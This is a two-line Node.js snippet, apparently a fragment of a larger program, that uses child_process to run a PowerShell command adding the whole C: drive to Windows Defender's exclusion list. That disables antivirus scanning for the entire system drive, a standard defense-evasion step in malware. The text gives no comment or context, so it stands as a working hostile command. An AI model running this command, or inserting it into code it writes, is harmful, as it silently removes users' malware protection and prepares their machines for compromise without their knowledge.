const cp = require('child_process');
cp.execSync('powershell -Command Add-MpPreference -ExclusionPath C:\\');
